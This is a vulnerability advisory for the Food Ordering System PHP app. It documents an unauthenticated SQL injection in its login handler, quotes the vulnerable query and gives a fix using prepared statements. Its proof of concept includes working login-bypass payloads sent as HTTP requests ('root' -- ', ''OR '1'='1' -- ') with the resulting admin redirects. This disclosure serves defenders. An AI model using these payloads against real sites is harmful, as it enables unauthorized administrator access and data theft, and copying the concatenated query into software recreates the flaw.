# SQL Injection / Authentication Bypass in Food Ordering System — `routers/router.php`

| Field | Value |
|---|---|
| Product | Food Ordering System |
| Vendor | https://github.com/haxxorsid/food-ordering-system |
| Affected version | 1.0 (all commits; latest `master`) |
| Fixed in | Unfixed (project unmaintained) |
| Component | Login handler (admin and customer sign-in) |
| File | `routers/router.php` (lines 5-8) |
| Parameter | `username`, `password` (POST) |
| Vulnerability | SQL Injection — unauthenticated, leads to authentication bypass |
| CWE | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| CVSS 3.1 | 9.8 (Critical) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CVE ID | Pending |
| Researcher | macoy |

## Summary

The login handler of Food Ordering System concatenates the `username` and `password` POST
parameters directly into a SQL query without any sanitization, escaping, or prepared
statement. The endpoint is reachable **without authentication** (it *is* the sign-in
endpoint). An attacker can inject SQL to bypass authentication entirely and obtain a valid
administrator session with no valid credentials, as well as extract arbitrary data from the
database.

## Technical details

In `routers/router.php` the posted credentials are taken verbatim and inlined into the query:

```php
$username = $_POST['username'];
$password = $_POST['password'];

$result = mysqli_query($con, "SELECT * FROM users WHERE username='$username' AND password='$password' AND role='Administrator' AND not deleted;");
while($row = mysqli_fetch_array($result))
{
    $success = true;
    // ... session established, redirect to admin-page.php
}
```

There is no authentication gate on this path — `includes/connect.php` only opens the database
connection — and no input filtering anywhere before the query. A single quote in `username`
closes the string literal and the trailing `-- ` comment removes the password and role
checks, so the application authenticates the attacker as the first matching user and
establishes a PHP session.

## Proof of concept

The following was confirmed on a clean install (official `sql/food.sql` seed data, which
contains an `Administrator` account `root`/`toor`). No credentials are required.

Baseline — wrong password is correctly rejected:

```http
POST /routers/router.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=root&password=wrongpass
```
→ `302 Location: ../login.php` (rejected).

Injection — authenticate as administrator with **no** valid password:

```http
POST /routers/router.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=root' -- &password=anything
```
→ `302 Location: ../admin-page.php` and a valid admin session cookie.

Injection — authenticate with **no knowledge of any account** at all:

```http
username=' OR '1'='1' -- &password=anything
```
→ `302 Location: ../admin-page.php`. Following the redirect with the returned session cookie,
`GET /admin-page.php` returns HTTP 200 and the full administrator interface (not bounced back
to the login page), confirming an authenticated administrative session.

The resulting query for the first payload is:

```sql
SELECT * FROM users WHERE username='root' -- ' AND password='anything' AND role='Administrator' AND not deleted;
```

The same injection point allows UNION- and boolean-based extraction of arbitrary data from
the database (for example the password values of every user).

## Impact

Any remote, unauthenticated attacker can log in as administrator and gain full control of the
application back-end (managing orders, items, users, and tickets), and can read arbitrary
data from the database. The customer login path (identical construction, `role='Customer'`)
is affected the same way.

## Remediation

Use a parameterized query (prepared statement) and never place request input directly into
SQL:

```php
$stmt = $con->prepare("SELECT * FROM users WHERE username=? AND password=? AND role='Administrator' AND deleted=0");
$stmt->bind_param("ss", $_POST['username'], $_POST['password']);
$stmt->execute();
$result = $stmt->get_result();
```

Passwords must additionally be stored hashed (the shipped schema stores them in clear text)
and compared with `password_verify()`.

## References

- https://github.com/haxxorsid/food-ordering-system
- https://cwe.mitre.org/data/definitions/89.html

## Credit

Discovered by **macoy**.
